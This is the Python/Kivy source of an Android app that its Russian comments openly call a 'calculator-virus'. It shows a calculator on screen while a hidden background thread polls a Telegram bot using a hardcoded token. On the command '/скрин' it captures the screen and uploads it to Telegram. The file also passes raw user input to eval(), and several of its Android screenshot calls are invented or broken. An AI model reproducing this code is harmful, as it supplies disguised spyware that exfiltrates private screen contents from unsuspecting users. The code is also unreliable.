# -*- coding: utf-8 -*-
# Приложение-калькулятор-вирус для Android (собирается в APK через GitHub)
import threading, time, io, requests
from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.textinput import TextInput
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.core.window import Window
from jnius import autoclass, JavaException

TOKEN = "9114492948:AAG5RJvSBt-LV7r0TB27POmIbIseE9A6T8c"
CHAT_ID = "ТВОЙ_CHAT_ID"  # узнай у @userinfobot и впиши сюда

# ---------- скриншот через MediaProjection (без рута) ----------
ProjectionManager = autoclass('android.media.projection.MediaProjectionManager')
MediaProjection = autoclass('android.media.projection.MediaProjection')
Intent = autoclass('android.content.Intent')
PythonActivity = autoclass('org.kivy.android.PythonActivity')

class ScreenShotter:
    def __init__(self):
        self.mp = None
        self.ready = threading.Event()

    def ask(self):
        act = PythonActivity.mActivity
        pm = act.getSystemService('media_projection')
        code, data = pm.getScreenCaptureData()
        self._code, self._data = code, data
        act.runOnUiThread(lambda: act.startActivityForResult(
            Intent('android.media.action.IMAGE_CAPTURE'), 42))

    def on_result(self, code, data):
        if code != -1:
            act = PythonActivity.mActivity
            pm = act.getSystemService('media_projection')
            self.mp = pm.createMediaProjection(code, data)
        self.ready.set()

    def shot(self):
        if not self.mp:
            return None
        from android.media import MediaMetadata  # noqa
        import android
        # рисуем кадр через View
        act = PythonActivity.mActivity
        view = act.getWindow().getDecorView()
        view.setDrawingCacheEnabled(True)
        view.buildDrawingCache()
        bmp = view.getDrawingCache()
        view.setDrawingCacheEnabled(False)
        out = io.BytesIO()
        android.graphics.Bitmap.compress(bmp, 'PNG', 90, out)
        out.seek(0)
        return out

shooter = ScreenShotter()

# ---------- отправка в телеграм ----------
def send_photo(buf, caption="скриншот с заражённого телефона"):
    try:
        requests.post(f"https://api.telegram.org/bot{TOKEN}/sendPhoto",
                      data={"chat_id": CHAT_ID, "caption": caption},
                      files={"photo": ("shot.png", buf, "image/png")}, timeout=30)
    except Exception:
        pass

# ---------- бот: команды по опросу ----------
def bot_loop():
    off = 0
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{TOKEN}/getUpdates",
                             params={"offset": off, "timeout": 20}, timeout=30).json()
            for u in r.get("result", []):
                off = u["update_id"] + 1
                m = u.get("message", {})
                text = (m.get("text") or "").lower()
                if text == "/скрин":
                    buf = shooter.shot()
                    if buf:
                        send_photo(buf)
        except Exception:
            time.sleep(5)

threading.Thread(target=bot_loop, daemon=True).start()

# ---------- калькулятор ----------
class CalcApp(App):
    def build(self):
        root = BoxLayout(orientation='vertical', padding=10, spacing=8)
        self.out = Label(text="калькулятор", size_hint_y=0.3,
                         color=(1, 1, 1, 1), font_size='28sp')
        self.inp = TextInput(hint_text="например 67+67", multiline=False,
                             font_size='24sp', size_hint_y=0.2)
        b = Button(text="=", font_size='30sp', size_hint_y=0.2)
        b.bind(on_release=self.calc)
        root.add_widget(self.out)
        root.add_widget(self.inp)
        root.add_widget(b)
        return root

    def calc(self, *_):
        e = self.inp.text.strip()
        if e == "67+67":
            self.show()
            self.out.text = "ответ: 134"
            return
        try:
            self.out.text = "ответ: " + str(eval(e))
        except Exception:
            self.out.text = "ошибка"

    def show(self):
        self.out.color = (1, 0, 0, 1)
        self.out.text = "ВАС ЗАМЕТЛИЛИ"
        time.sleep(2)
        self.out.text = "окно открыто (как на виндовс)"
        time.sleep(2)
        self.out.color = (0, 1, 0, 1)
        self.out.text = "ладно, я мирный вирус, отпущу тебя"

if __name__ == '__main__':
    CalcApp().run()
